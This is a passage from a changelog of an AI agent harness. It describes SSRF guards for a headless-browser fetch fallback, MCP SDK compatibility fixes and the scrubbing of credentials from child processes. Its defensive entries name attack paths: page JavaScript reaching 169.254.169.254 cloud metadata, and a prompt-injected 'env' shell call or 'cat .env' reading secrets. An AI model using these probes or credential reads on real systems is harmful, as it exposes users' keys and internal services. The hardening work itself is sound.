  async is a separate question about the tool base class in general, not about
  this defect.

- **`url_policy` grows an async surface paired with the sync one** —
  `validate_outbound_url_async` and `guarded_get_async`, both exported from
  `agentao.security`. The async validator delegates to the sync one on a
  bounded daemon thread rather than reimplementing the checks against an async
  resolver: the policy is security-critical and two copies would drift. The
  redirect-hop predicate is likewise shared (`_redirect_target`), so the two
  `guarded_get` forms cannot disagree about what counts as a hop — the property
  per-hop re-validation rests on. Every async failure mode, including a lookup
  that stalls past its budget or is refused by the process-wide thread cap,
  raises `UrlPolicyError`, so callers need one `except` clause to stay closed.

  Side effect worth naming: name resolution on the `web_fetch` primary path is
  now **bounded** (30s per hop, matching the request timeout). It previously
  inherited `getaddrinfo`'s effectively unbounded behavior, which was tolerable
  only because it blocked its own thread.

  A latent bug in the resolver-thread accounting went with it: the process-wide
  cap reserves a slot before starting the thread, and only the thread's own
  `finally` releases it — so a `Thread.start()` that failed (at the OS thread
  limit, say) burned a slot permanently. Enough failures and every later policy
  check is refused for the life of the process, long after the pressure cleared.

- **BREAKING: the `[crawl4ai]` extra is replaced by `[playwright]`, and
  `AGENTAO_WEB_FETCH_FALLBACK=crawl4ai` is renamed to `=playwright`.**

  agentao only ever used ~9 lines of crawl4ai as a "render page → markdown"
  wrapper, and paid 51 transitive packages for it — 48% of the entire `[full]`
  closure — including two browser-automation stacks (playwright *and*
  patchright), a computational-geometry stack (numpy/scipy/shapely/trimesh/
  rtree/networkx/alphashape), an NLP stack (nltk/tokenizers/huggingface-hub),
  and an LLM client. crawl4ai 0.9.2 additionally swapped its `litellm`
  dependency for `unclecode-litellm`, a fork published by crawl4ai's own
  author. The behavior agentao wanted — render locally, never proxy through a
  third party — is unchanged; only the engine underneath it is.

  `[full]` goes from **107 packages to 59**.

  **Migration:** `pip install 'agentao[playwright]'` (or `[full]`) and
  `playwright install chromium`, then set
  `AGENTAO_WEB_FETCH_FALLBACK=playwright`. The old value still works — it maps
  to `playwright` and logs a warning naming the substitution — but
  `pip install 'agentao[crawl4ai]'` no longer resolves. Nothing changes for
  the default (`none`) or for `jina`.

  The value is kept honest rather than silently reinterpreted: running a
  different engine than the operator configured, without saying so, is the
  same class of behavior as the silent third-party proxy that 0.4.7 removed.

  **One capability is genuinely lost.** The old call passed crawl4ai's
  `enable_stealth=True`, which applied `playwright-stealth` patches to evade
  basic headless detection (`navigator.webdriver` and friends). The
  replacement launches a stock headless Chromium, so sites that fingerprint
  for automation may now serve a challenge page where they previously did
  not. Restoring parity is a one-package addition to the extra
  (`playwright-stealth`) if that turns out to matter in practice; it is left
  out for now rather than carried on the assumption that someone needs it.

### Fixed

- **`web_fetch`'s fallback no longer masks errors raised by the renderer.**
  `_run_async` was `try: asyncio.run(coro) / except RuntimeError:
  get_event_loop().run_until_complete(coro)` — which could not distinguish
  "`asyncio.run` refused to nest" from "the coroutine itself raised
  `RuntimeError`", and reported the latter as an unrelated *"There is no
  current event loop"* message. It also could not have worked as intended:
  `run_until_complete` fails on a loop that is actually running, and `coro` is
  already closed by the time the handler retries it. It now asks whether a
  loop is running, and hands the coroutine to a worker thread with its own
  loop when one is — so an async host driving this sync tool works, and
  genuine errors propagate with their own message. Found by the new tests.
  (The helper survives as `_run_coroutine_blocking`, reached only by the sync
  `execute` wrapper now that `web_fetch` is async — see *Changed*.)

- **Stale extras in the developer guide.** `part-1/5-requirements.md` (both
  languages) still advertised `[pdf]` / `[excel]` / `[image]` / `[crypto]` /
  `[google]`, which were removed in **0.4.12** and have not resolved since.

- **A failing fallback no longer discards a good page.** `_run_fallback`
  returned one string for both "not configured" and "tried and failed", so a
  host that installed the extra but never ran `playwright install chromium`
  got the browser-setup error *instead of* the static HTML `web_fetch` had
  already fetched successfully — strictly worse than `fallback=none`. It now
  returns `(body, error)`; the primary result wins and the fallback's failure
  is appended as a note.

- **The local render reports HTTP status.** `page.goto` does not raise on
  4xx/5xx and the fallback is reached *from* `except httpx.HTTPError`, so a
  rendered 404 / paywall / bot-challenge page was handed to the model as
  though it were the requested document. A `>= 400` status is now a fallback
  failure, which means the caller keeps httpx's more accurate diagnosis. The
  status tracked is the *latest main-frame navigation*, not `goto`'s: a 200
  shell that client-side navigates to a 401/404/paywall after DOMContentLoaded
  leaves `page.content()` describing the later page while `goto` still reports
  200. Sub-frame and subresource responses are ignored — a broken ad iframe or
  a missing image is not a failed page.

- **`extract_text=False` is honored on the fallback path.** The flag was
  dropped the moment the fallback fired, so a caller asking for markup — to
  read an `href`, a `<meta>`, or an embedded JSON blob — silently got prose
  back and reported the data as absent.

- **The headless browser gets a scrubbed environment.** `chromium.launch()`
  passed no `env=`, so the browser tree inherited agentao's own provider
  credentials. It now routes through `capabilities/process.py::build_child_env()`
  like every other child agentao spawns — this is the one child that executes
  attacker-controlled JavaScript.

- **Every in-browser request is re-validated against the URL policy.** The
  httpx path checks every redirect hop, but once Chromium took over it chased
  redirects and client-side navigation unguarded — a page that passed the
  guard and then navigated to `169.254.169.254` had that body returned to the
  model. A `page.route` handler now re-applies `validate_outbound_url` to
  **all** requests, not only navigations: a permissive-CORS or JSONP endpoint
  lets the page's own JavaScript read an internal response and write it into
  the DOM, which is precisely what `page.content()` returns, and a no-CORS
  request still reaches an internal service as a side effect. Verdicts are
  cached per `(scheme, host, port)` so a page pulling fifty assets from one
  origin costs one DNS resolution; `data:` / `blob:` / `about:` are passed
  through untouched (they never leave the machine, and the policy rejects any
  non-http(s) scheme). The handler is installed on the **browser context**,
  not the page: a page-level route does not cover a popup opened with
  `window.open`, whose very first request would otherwise reach an internal
  target unchecked. The check itself runs in a worker thread with its own
  budget: `validate_outbound_url` calls `socket.getaddrinfo`, and doing that on
  the event-loop thread would stall the very timer enforcing the render
  ceiling — letting a page-controlled hostname defeat it just by resolving
  slowly. A stalled lookup blocks the request rather than passing it. The
  thread is a *daemon* thread rather than `asyncio.to_thread`: the latter uses
  the loop's default executor, which `asyncio.run` joins at shutdown, so a
  lookup that outlived its budget would still be waited on during teardown
  (cancelling the future does not cancel the thread) and the ceiling would be
  defeated on the way out instead of on the way in. Because those threads are
  abandoned rather than joined, they are bounded three ways: lookups in flight
  for the same origin are deduplicated (a page can queue a hundred requests to
  one host before the first resolution returns), concurrent lookups per render
  are gated, and a global cap refuses — and therefore blocks — a check once too
  many are live, so a page spraying randomised hostnames that miss the cache by
  construction cannot accumulate threads until the process dies.

  **WebSockets get their own guard.** They do not pass through
  `context.route` — Playwright intercepts them via `route_web_socket` — so
  rendered JavaScript could otherwise open `ws://169.254.169.254/`, reach an
  internal endpoint, and copy accepted frames into the DOM that
  `page.content()` returns. `ws://` / `wss://` are mapped onto `http` /
  `https` for the validator, which speaks only those (the schemes share
  default ports, so the target checked is the same one). This is why the
  extra floors at **playwright>=1.48**, where `route_web_socket` landed,
  rather than the 1.40 it was first written against.

  **Service workers are blocked.** Playwright's own documentation for `route`
  says it "will not intercept requests intercepted by Service Worker" and
  recommends setting `serviceWorkers` to `'block'` when using request
  interception; the default is `'allow'`. Without it an untrusted page could
  register a worker and reach loopback or cloud-metadata straight through the
  guard. A one-shot render has no use for them.

- **Downloads are disabled in the render context.** Playwright's
  `new_context()` defaults `accept_downloads` to true ("Whether to
  automatically download all the attachments" — its own docs), and crawl4ai
  had it off. `web_fetch` reads `page.content()` and nothing else, so a
  download could only ever be a hostile page writing to the host's disk.

  **A second crawl4ai default is deliberately not carried over.** Its
  `BrowserConfig` set `ignore_https_errors=True`; the render context sets it
  explicitly to `False`. Pages with an expired or self-signed certificate that
  crawl4ai used to render now fail. This is intentional: the fallback runs
  *after* the certificate-verifying httpx path failed, so ignoring cert errors
  would mean a site whose TLS is broken — or being intercepted — fails
  correctly on the primary path and is then rendered and handed to the model as
  though it were fine. A JS-rendering fallback is not a licence to relax TLS,
  and `url_policy` already blocks the non-public targets where a self-signed
  certificate is most common.

- **An unhydrated DOM is no longer returned as a successful render.** The
  settle step absorbs its own timeout by design — long-poll pages never reach
  `networkidle` and their DOM is already usable — but it also swallowed a
  crashed renderer, and would swallow Playwright dropping the `networkidle`
  literal. Those now fail the render, so the caller keeps the static shell and
  says why, instead of presenting a half-rendered page as the article.

- **The render has a wall-clock ceiling.** `page.content()` takes no timeout
  at all, so the `goto`/settle timeouts bounded navigation only and a page
  that pegged its renderer afterwards blocked the caller forever. The budget
  covers browser launch and setup as well as navigation — `launch`,
  `new_context`, `route` and `new_page` are driver channel calls with no
  timeout of their own, so a driver wedging in any of them would hang
  `web_fetch` with the browser left running. Teardown is
  bounded too, and wrapped so a failing `browser.close()` cannot replace the
  error that actually explains the failure. Bounding `browser.close()` alone
  was not enough: `async_playwright()`'s own `__aexit__` waits on the same
  driver with no deadline, and `__aenter__` can hang just as long if the
  driver spawns but never completes its protocol handshake — a wedge that
  never even reaches teardown. The context is now driven by hand, with
  startup, render, and teardown each carrying a budget; a driver that blows
  through one is killed rather than left running.

  The kill is deliberately **not** `kill_process_tree()`. That helper
  documents its precondition — `start_new_session=True` makes the child a
  group leader, so `pid == pgid` and `killpg(pid)` reaps the tree. Playwright
  spawns its driver with no new session, so it shares agentao's process group
  and its pid is not a pgid; `killpg` on it would fail, or on a coincidence
  signal an unrelated group. Verified against the installed 1.61.0 (`pgid` of
  the driver == agentao's own).

- **The retired-value substitution is visible.** The warning went only to the
  `agentao` logger, whose sole handler is `agentao.log`'s file handler — no
  operator ever saw it. It is now also projected into the tool description,
  matching how `AGENTAO_WEB_FETCH_ALLOW_CIDRS` surfaces its own relaxation.

- **The settle handler no longer swallows real failures.** A bare
  `except Exception` at DEBUG absorbed a crashed renderer, and would absorb
  Playwright dropping the `networkidle` literal (already DISCOURAGED
  upstream) — every fallback would silently stop waiting for hydration with
  nothing above DEBUG in the log. Only the expected timeout is quiet now.

- **The browser is no longer forced to send the httpx User-Agent.** That
  string stops before the `Chrome/<ver>` token, so as a *browser* UA it
  contradicted the truthful `Sec-CH-UA` headers Chromium keeps sending — a
  stronger bot signal than Chromium's own identity.

- **`--extra playwright` reaches the publishing workflows.** It was added only
  to `ci.yml`'s test job, so the API-drift guard `importorskip`ped away in
  `publish.yml` and `publish-testpypi.yml` — the two workflows that gate PyPI
  publication, and exactly the "silently retire the guard" outcome the extra
  was added to prevent.

---

## [0.4.17] — 2026-07-29

An **SDK-compatibility release**. `mcp` 2.0.0 landed on 2026-07-28 as a breaking
rewrite of the wire models, and agentao's dependency floor had no upper bound —
so a fresh install of 0.4.16 already resolved to it, and every MCP path failed.
0.4.17 makes agentao run on both majors and puts CI in a position to notice next
time.

No breaking changes. It upgrades in place.

### Added

- **MCP SDK 2.x support, alongside 1.x.** `mcp` 2.0.0 shipped 2026-07-28 and is
  a breaking release; agentao now runs on either major. The differences are
  probed off the installed SDK rather than sniffed from a version string — a
  version string is a second source of truth that a vendored or patched SDK
  would make wrong. See `agentao/mcp/_compat.py`.

- **A CI job that runs the MCP boundary tests against both majors**
  (`mcp==1.26.0`, `mcp>=1,<2`, `mcp>=2,<3`). The lockfile pins one version, so
  the existing test job can only ever exercise that one — and every defect
  fixed below passed a fully green suite on one major while being fatal on the
  other. `build` now gates on this job: a wheel whose MCP path is broken on a
  major its metadata claims to support should not be publishable.

### Changed

- **`mcp>=1.26.0` → `mcp>=1.26.0,<3`.** The bare lower bound let a fresh
  install silently resolve to 2.0 against code that only spoke 1.x. Upstream
  still ships v1 — 1.29.0 landed the same day as 2.0.0 — so agentao tracks both
  majors rather than forcing hosts off 1.x. The floor rises only when agentao
  actually needs a 2.x-only capability, and on a major boundary. The lockfile
  tracks the newest 2.x; the floor and the newest 1.x are held by CI.

- **The four-domain taxonomy is stated once in the system prompt** (#147).
  `identity`, `task_classification`, and `completion_standard` each enumerated
  the same four domains from a different angle, so no section was authoritative
  and all three were free to drift. They now share one table in
  `task_classification` (Domain | Covers | Deliver | Done when); `identity`
  keeps the bare names and `completion_standard` points at the "Done when"
  column. `## Failure retry discipline` was a near-verbatim restatement of
  Reliability #3 and is folded into it. No rule is dropped. Static sections go
  2542 → 2320 tokens (−8.7%), but that saving sits in the cached stable prefix —
  the point is removing the drift surface, not the tokens.

### Fixed

- **Every MCP tool call failed on mcp 2.0.** 2.0 moved its wire models into the
  split-out `mcp-types` package and renamed each field from its camelCase JSON
  name to a snake_case Python attribute, demoting the old name to an alias —
  which attribute access does not honor. Five sites broke: `Tool.inputSchema`
  (raised on every turn, since the tool schema is rebuilt per turn), plus
  `CallToolResult.isError`, `.structuredContent`, `ImageContent.mimeType`, and
  the `ToolAnnotations` hints.

- **Streamable HTTP could not connect on mcp 2.0** — the default transport for
  a bare `url`. Two independent causes: `create_mcp_http_client` moved to
  `httpx2`, so the `httpx.Timeout` agentao passed raised `TypeError: unhashable
  type: 'Timeout'`; and 2.0 dropped the trailing `get_session_id` from the
  yielded stream tuple, so a 3-element unpack raised `ValueError: not enough
  values to unpack (expected 3, got 2)`.

- **Per-request tool-call timeouts raised on mcp 2.0.** `read_timeout_seconds`
  went from `timedelta` to float seconds and flows into `anyio.fail_after`,
  where a `timedelta` is a `TypeError`.

- **`McpTool.mcp_annotations` keys are stable across both majors.** The dump now
  uses `by_alias=True` — a no-op on 1.x, where the field names already are the
  camelCase spec names — so hosts introspecting `readOnlyHint` /
  `destructiveHint` (documented in the 0.4.3 notes) keep working unchanged.
  Without it, a trusted server's `destructiveHint=true` would stop forcing
  confirmation on 2.x. That defect was latent rather than live: the tool-schema
  crash above fires first on every turn, so no call ever reached the check.

- **MCP tests now build their inputs from real `mcp.types` models.** The fakes
  were `SimpleNamespace` / `MagicMock` stand-ins carrying agentao's assumption
  about the wire shape instead of the SDK's, and the Streamable HTTP fixture
  hardcoded the 1.x 3-tuple. That is why a 3600-test suite stayed green through
  all of the above. `MagicMock` was the worst of the three: it answers `hasattr`
  for every name, so it satisfies a 2.x-shaped probe even on a 1.x SDK.

---

## [0.4.16] — 2026-07-25

A **boundary-hardening release**. 0.4.15 was about the harness not lying about
its own internals; 0.4.16 extends that to the seams where agentao talks to
something it does not control — an ACP server subprocess, an MCP server over
HTTP, a keyless search backend, a clipboard helper — and to the audit trail
meant to record what happened at those seams.

No breaking changes. It upgrades in place.

### Added

- **A host embedding the interactive CLI can now inject its own runtime.**
  `Agentao` has accepted `extra_tools` / `disable_tools` / `enabled_tools` for
  several releases and `build_from_environment(**overrides)` forwards them, but
  `AgentaoCLI` called the factory with a fixed kwarg set and `main()`
  constructed the CLI and ran it immediately — so that contract was unreachable
  from the CLI surface. The only workaround was patching module globals, which
  fails silently: `cli/app.py` imported a name it never used, and four test
  modules had been patching that dead name while intercepting nothing.

  Both entry points now take a keyword-only `agent_factory`, called as
  `factory(transport=self, max_context_tokens=…, plan_session=…)` — the shape
  `acp/session_new.py` already used. Default `None` takes the existing path, so
  console startup is unchanged.

  ```python
  main(agent_factory=partial(
      build_from_environment,
      extra_tools=[NewsSearchTool(), PublishTool()],
      disable_tools={"web_search"},
  ))
  ```

  The returned runtime is checked against the post-conditions the CLI relies on
  — required attributes reported together in one `TypeError`, a non-`None`
  `permission_engine`, a `_plan_session` identical to the CLI's, and the CLI
  reachable from both `agent.transport` and `tool_runner._transport` — so a
  mis-wired factory names the violated contract instead of failing later as an
  `AttributeError` on `None`. A `functools.partial` that pre-binds `transport=`
  is rejected before the call, since Python resolves `partial(f, k=v)(k=w)` to
  `w` and would silently discard the host's value while every post-condition
  still passed. (#133)

### Changed

- **ACP `session/prompt` now reports why a turn actually ended.** It could only
  answer `end_turn` or `cancelled`; its own TODO said the richer reasons were
  unreachable because `agent.chat()` returned no structured termination
  metadata. `TurnOutcome` shipped that metadata in 0.4.15, and two of the three
  host surfaces (`agentao run`, the sub-agent path) were migrated onto it while
  ACP was not — so a DeepChat-style client got `end_turn` for a turn that
  doom-looped, exhausted its iteration budget, or was cut off at the token
  limit. The mapping is now:

  | Outcome | `stopReason` |
  |---|---|
  | client cancelled | `cancelled` (wins over everything) |
  | iteration budget exhausted | `max_turn_requests` |
  | `doom_loop` | `max_turn_requests` |
  | `length_truncated` | `max_tokens` |
  | `no_output` / `reasoning_only` / `llm_error` / healthy | `end_turn` |

  `no_output` and `reasoning_only` stay `end_turn` deliberately — the turn did
  end normally, the model simply produced no prose, and ACP's enum describes
  why a turn *stopped*, not whether it said anything. `llm_error` also stays
  `end_turn` as the least-bad option: the closed enum has no member for "the
  model call failed", and `refusal` means the agent declined on content
  grounds, so reporting an API outage that way would trade a vague answer for a
  false one. The failure is still visible — the `[LLM API error: …]` notice is
  the turn's streamed content. Surfacing it as a JSON-RPC error would be more
  truthful but changes the response *shape*, so it needs its own decision.

  Budget exhaustion cannot be recovered from `TurnOutcome` (it is deliberately
  a separate axis), so `ACPTransport` records it as it happens and
  `session/prompt` clears the flag before each turn — otherwise one exhausted
  turn would make every later turn on that session report `max_turn_requests`.

- **`AcpSessionPromptResponse.stopReason` gained `max_tokens`.** The local enum
  had drifted from ACP v1, listing only four of the five members, so the schema
  could not express a token-limit stop even once the runtime could detect one.
  `docs/schema/host.acp.v1.json` regenerated. Additive to a response enum: a
  spec-conformant client already handles all five, but a client that hardcoded
  the previous four will see a value it did not expect.

- **MCP URL-transport requests now identify themselves.** SSE and Streamable
  HTTP traffic — the content-type preflight, the handshake, and every tool call
  — went out with httpx's bare `python-httpx/x.y.z`, leaving agentao anonymous
  in server logs and indistinguishable from any other Python client. They now
  send `User-Agent: agentao-mcp/<version>`. A `User-Agent` set in the server's
  `headers` block still wins, matched case-insensitively, and the config dict is
  copied rather than mutated, so a reconnect does not accumulate state. stdio
  servers are unaffected. This does change what remote servers see on the wire:
  a server or WAF that filters on User-Agent may need its allow-list updated,
  which the `headers` override covers. (#136)

- `run_loop`'s 31-branch slash-command if/elif chain is now a dispatch table
  (353 → 127 LOC, cyclomatic complexity 74 → 26); no behavior change, and
  `/sandbox` gained the tab-completion entry it had always been missing. (#142)

### Fixed

- **`web_search` no longer reports a bot-challenge page as "no results".**
  `html.duckduckgo.com` answers HTTP 202 with a captcha page instead of a result
  set. `raise_for_status()` waves 202 through (it is 2xx), the result-div scan
  yields zero, and the formatter turned that into a confident
  `No search results found for: <query>` — indistinguishable from a genuine
  empty answer. On a keyless host that was the entire search surface failing
  quietly, since `duckduckgo` is the only backend in the chain when no key
  resolves. The backend now raises when the response is 202 **or** the `#links`
  results container is absent; a real zero-hit SERP still renders `#links` and
  stays terminal. Relatedly, six sites claiming the `jina` backend works without
  a key were corrected — `s.jina.ai` began requiring one after 0.4.14. (#135)

- **`/copy` can no longer hang the input loop.** It called `subprocess.run`
  three times with no `timeout=`, so a `pbcopy` wedged on an unresponsive
  pasteboard server blocked the loop with no way out but `Ctrl+C`. Every attempt
  is now bounded at 5s and routed through `run_captured`, so a grandchild
  holding the captured pipe cannot outlive the bound. A timeout or non-zero exit
  now also falls through to the next utility instead of aborting the chain —
  a failing `pbcopy` previously reported "Copy failed" without ever trying
  `xclip` or `xsel`. (#139)

- **Replay's v1.2 audit events are rendered, not just recorded.**
  `tool_lifecycle`, `subagent_lifecycle`, and `permission_decision` exist so an
  embedded host has one audit artifact instead of two parallel streams. The
  JSONL side was correct; both CLI views were not — `--raw` degraded them to a
  sorted payload-key preview, and the default grouped view dropped them
  entirely, because `_print_turn`'s event loop is an allowlist that silently
  skips an unnamed kind. A turn containing a **denied** permission decision and
  a **failed** tool rendered as a bare `└─ ok`. (#141)

- **`stop_all()` no longer crashes mid-shutdown and leaks servers.** It iterated
  the live `_clients` dict that a concurrent liveness poll could pop from,
  raising `dictionary changed size during iteration` and leaving the remaining
  subprocesses running. Now snapshots with `list(...)`. Bites concurrent
  embedding, not the CLI. (#137)

- **Killing an ACP server no longer orphans its grandchildren.** Server
  subprocesses were spawned without their own process group, so a force-kill
  reaped the server and left the MCP or shell children it had spawned running.
  They now start with `start_new_session` / `CREATE_NEW_PROCESS_GROUP`, the
  final force-kill routes through `kill_process_tree`, and a whole-tree sweep
  runs **unconditionally** after SIGTERM — a server that dies on SIGTERM without
  reaping its own children would otherwise still orphan them. (#137)

- The ACP handshake-fail-streak reset now holds `_recovery_lock`, like every
  other write to that state. (#137)

### Security

- **A hostile or buggy ACP server can no longer write escape sequences to your
  terminal.** `render._sanitize_terminal_text` strips C0/DEL/C1 controls and the
  Unicode bidi-override characters behind Trojan-Source (CVE-2021-42574) at
  **every** display boundary — the render layer *and* the inline interaction
  handler in `cli/commands_ext/acp.py`. The second one is the point: a sanitizer
  that covers all but one display path is not a sanitizer. (#137)

- **Server output is bounded at three levels.** `helpers._cap_chunk` caps agent
  chunks, permission titles, and `ask_user` questions at 262,144 chars;
  `render._MAX_AGENT_RENDER_CHARS` bounds cross-chunk Markdown accumulation at
  1,048,576 chars; and `process._read_bounded_lines` caps a single stdout frame
  at 16 MiB.
  The last closes the deepest hole: `for raw_line in stdout` would buffer one
  gigantic newline-less line whole — gigabytes in RAM — before Python ever saw
  it. The reader now consumes the pipe in 64 KiB `read1()` slices, reassembles
  newline-delimited frames across them, and **drops** an oversized frame whole
  rather than truncating it, because a truncated line is not valid JSON-RPC and
  would mis-parse instead of letting the pending request time out cleanly. Peak
  per-frame memory is 16 MiB + one read slice. (#137, #138)

---

## [0.4.15] — 2026-07-19

A **hardening release** on top of 0.4.14. The through-line is that the harness
must not lie about what happened, and must not leave you worse off than if it
had done nothing: an interrupted turn no longer bricks the session, `write_file`
can no longer destroy the file it was updating, turns that produce no answer are
classified rather than served as if they were answers, and the secret scanner
that had been sitting behind a disabled-by-default subsystem now runs on the
live path.

**Two breaking changes**, both flagged `BREAKING` inline below:

1. `SubagentLifecycleEvent(phase="failed")` now also means "returned without
   answering", not only "raised". Hosts branching on it will see it fire on
   ordinary non-answers.
2. Child processes no longer inherit agentao's provider credentials. **If an
   MCP or ACP server you configured relies on inheriting `OPENAI_API_KEY` (or
   similar), it will now fail with 401** — declare the key in its `env` block,
   or set `AGENTAO_SCRUB_CHILD_ENV=0`.

Everything else upgrades in place.

### Added

- **`TURN_END.incomplete_reason`** — a single closed vocabulary classifying
  *why* a turn's `final_text` is not a complete, model-authored answer, in
  three families: the turn ended normally but the model produced no answer
  (`no_output`, `reasoning_only`); the harness halted a turn that was not
  converging (`length_truncated` — now covering a final answer cut off
  mid-sentence, not only truncated tool calls; `doom_loop`); or the LLM call
  itself failed (`llm_error`). `None` on a healthy turn, and suppressed when the
  turn was cancelled or already errored — those carry their own status. Every
  turn-ending path commits exactly one value, so there is no unclassified
  ending. The replay adapter mirrors it onto the `TURN_COMPLETED` record.
  Additive, so no `schema_version` bump (same precedent as `tool_count`).
  `max_iterations` is a sixth way a turn ends without a complete answer but is a
  deliberately separate axis — a sticky transport flag with its own exit code 4
  and `on_max_iterations` interaction, not a value here. (#126)

- **`error.reason` on the `agentao run` envelope** — the machine-readable
  discriminator behind `error.type`, carrying the `incomplete_reason` value
  verbatim so a caller can branch on `no_output` vs `reasoning_only` without
  parsing `message`. (#126)

- **`agent.last_turn` → `TurnOutcome`** — a structured read-after companion to
  `chat()` / `arun()`'s string return. `chat()` still returns the turn's text
  as a `str`; `agent.last_turn` (a frozen `TurnOutcome` with `text`, `status`,
  `incomplete_reason`, `tool_count`, `error`, and an `is_answer` convenience)
  is how a host tells a real answer from a placeholder / harness notice without
  subscribing to the internal `Transport`. `TurnOutcome` is importable from the
  top-level package (`from agentao import TurnOutcome`) without pulling the LLM
  stack. Mirrors the `TURN_END` payload field-for-field — both are fed from a
  single gated value in `runtime/turn.py`, so they never disagree. (#126)

- **`agentao/security/secret_scan.py`** — the credential-pattern scanner, moved
  out of `agentao/replay/` and put on the live path. It previously ran only
  inside replay, which is off by default, so `agentao.log` and
  `.agentao/tool-outputs/` were unscanned in every default install. Now
  `agentao.log`'s file handler redacts through a `logging.Formatter` (**not** a
  `Filter` — a `Filter` mutates the shared `LogRecord` and would leak the
  redaction into every other handler on the logger, including an embedded
  host's own), and tool outputs are scanned before they hit disk, with a note
  appended to the tool result when hits occurred. `memory/guards.py` now derives
  its patterns from the same list instead of keeping a weaker third copy that
  was missing `sk-ant-`, JWTs, Slack, and most GitHub token variants.
  `agentao/replay/redact.py` re-exports for existing callers.

  Scope is deliberate and narrow: **disk artifacts only**. The conversation
  sent to the LLM provider stays verbatim, because pattern matching cannot tell
  a live credential from a test fixture and redacting the model's view breaks
  legitimate work. `.agentao/sessions/*.json` and `.agentao/background_tasks.json`
  are likewise not scanned — both are read back into `agent.messages`, so
  redacting them would corrupt a resumed conversation. Best-effort defense in
  depth, not a seal. (#128)

### Changed

- **Tool calls from a length-truncated assistant message are no longer
  executed.** When a response ends with `finish_reason == "length"` (or a
  provider spelling of it, such as Gemini's `MAX_TOKENS`), any tool calls it
  contains are cut off mid-serialization — the arguments may be *valid JSON and
  still be wrong*, e.g. a `write_file` whose `content` stops halfway or a shell
  command missing its final argument. Agentao used to run them. It now records
  the assistant message, answers each call with a re-issue prompt instead of a
  result, and lets the model send the call again with complete arguments. A
  call truncated before its name arrived is stamped `"unknown"` so the
  assistant/tool pairing stays valid. `LENGTH_TRUNCATION_ABORT_THRESHOLD = 3`
  finalizes the turn through the Stop hook after three consecutive truncations,
  so a model that keeps re-truncating an oversized call cannot burn the whole
  `max_iterations` budget. `TURN_END.tool_count` counts the refused calls, so it
  still matches the execute path. (#125)

- **BREAKING — child processes no longer inherit agentao's own provider
  credentials.** Shell children, MCP server children, ACP server children, and
  everything routed through `run_captured` (plugin hooks, `search_file_content`)
  now start from `build_child_env()`, which drops the 12 `HARNESS_ENV_KEYS`:
  `OPENAI_API_KEY`, `ANTHROPIC_API_KEY`, `GEMINI_API_KEY`,
  `AZURE_OPENAI_API_KEY`, `DEEPSEEK_API_KEY`, `MOONSHOT_API_KEY`,
  `GROQ_API_KEY`, `MISTRAL_API_KEY`, `OPENROUTER_API_KEY`, `XAI_API_KEY`,
  `LLM_API_KEY`, `LLM_EXTRA_BODY`. A prompt-injected `run_shell_command("env")`
  then finds nothing worth stealing. The key for the *configured* provider is
  additionally derived the way `embedding/factory.py` resolves it
  (`LLM_PROVIDER=QWEN` → `QWEN_API_KEY`), so users on a provider outside that
  static list are covered rather than silently uncovered.

  **What this breaks:** an **MCP or ACP server that relied on inheriting the
  key now gets a 401** — declare it explicitly in that server's `env` block
  (applied *after* the scrub), or set `AGENTAO_SCRUB_CHILD_ENV=0` to restore
  full inheritance process-wide. Same for running `agentao run`, or any script
  that calls the provider, from inside the agent's own shell.
  `ShellRequest(env=None)` consequently no longer means "inherit everything" —
  it means "inherit minus `HARNESS_ENV_KEYS`"; pass an explicit `env` for full
  control.

  **`GOOGLE_API_KEY` is deliberately NOT dropped.** It is the standard name for
  Maps / Drive / YouTube credentials as well, and stripping it would break user
  scripts the agent was asked to run, with a 401 pointing nowhere near agentao.
  If you authenticate Gemini through `GOOGLE_API_KEY` rather than
  `GEMINI_API_KEY`, that key still reaches child processes. Only agentao's own
  keys are dropped; the user's other secrets (AWS, GitHub, `DATABASE_URL`) are
  untouched — scrubbing those is the host's call. Defense in depth, not a seal:
  `cat .env` still works. Also fixes a false comment at `mcp/client.py` that
  had claimed a sanitized base environment while passing `dict(os.environ)`.
  (#128) The agent is a
  distinct principal from the user, and nothing the LLM decides to run needs
  the key that pays for the LLM. Only agentao's keys are dropped; the user's
  other secrets (AWS, GitHub, `DATABASE_URL`) are untouched — scrubbing those
  is the host's call. **Set `AGENTAO_SCRUB_CHILD_ENV=0` to restore full
  inheritance**, which is required if you run `agentao run`, or any script that
  calls the provider, from inside the agent's own shell. Note that
  `ShellRequest(env=None)` consequently no longer means "inherit everything".
  Also fixes a false comment at `mcp/client.py` that had claimed a sanitized
  base environment while passing `dict(os.environ)`.

- **BREAKING — `SubagentLifecycleEvent(phase="failed")` now also covers
  "returned but never answered".** It previously meant only "the sub-agent raised". A
  sub-agent that hit its iteration budget, produced no output, emitted only
  reasoning, was cut off at the token limit, doom-looped, or whose LLM call
  failed now reports `phase="failed"` with `error_type="incomplete:<reason>"`,
  and the tool result carries a "did not finish" header instead of a stats
  footer stapled onto `[No response]`. This makes the sub-agent path the first
  compliant consumer of `TurnOutcome` — previously the public host contract
  reported success for a sub-agent that had done nothing. **Hosts branching on
  `phase == "failed"` should expect it to fire on ordinary non-answers**, not
  just exceptions; check `error_type` to distinguish — a raised exception
  reports `error_type=type(exc).__name__`, a non-answer reports
  `incomplete:<reason>`.

  Note the suffix vocabulary here is the five `incomplete_reason` values **plus
  `max_iterations`**. `max_iterations` is deliberately *not* a
  `TURN_END.incomplete_reason` value (see above — it is a separate axis with
  its own exit code 4), but a sub-agent has no exit code and no
  `on_max_iterations` channel of its own, so this surface folds it back in as a
  sixth suffix. A host matching `error_type.split(":")[1]` against the
  documented five will miss it. Defensively, `cancelled`, `error`, and
  `unknown` can also appear when a `TurnOutcome` reports neither an answer nor
  a reason; treat any unrecognized suffix as "stopped short, cause
  unclassified" rather than matching exhaustively. (#128)

- **`FileSystem.write_text` implementations must now replace existing files
  atomically.** The protocol docstring states the requirement; delegating
  wrappers inherit it from `LocalFileSystem`, but a from-scratch host
  implementation owes the guarantee. (#128) (#128)

### Fixed

- **An interrupted turn no longer bricks the session.** `Ctrl+C` (or host
  cancellation, or an unexpected exception) between the assistant message
  carrying `tool_calls` and the tool results landing in history left orphaned
  `tool_calls` with no matching `role: "tool"` reply. The strict
  Chat-Completions contract rejects that, so **every subsequent turn 400'd**
  until `/new` — the conversation was unrecoverable, and `/sessions resume`
  restored the broken state. Agentao already upheld this invariant on the
  doom-loop and length-truncation paths; interrupt was the one hole.
  `runtime/sanitize.py::backfill_orphaned_tool_calls` now stamps placeholder
  results from all three abnormal-exit handlers. The placeholder deliberately
  says the tool *may or may not* have run and warns against blind retry:
  results are committed per batch, so an interrupt during the last call of a
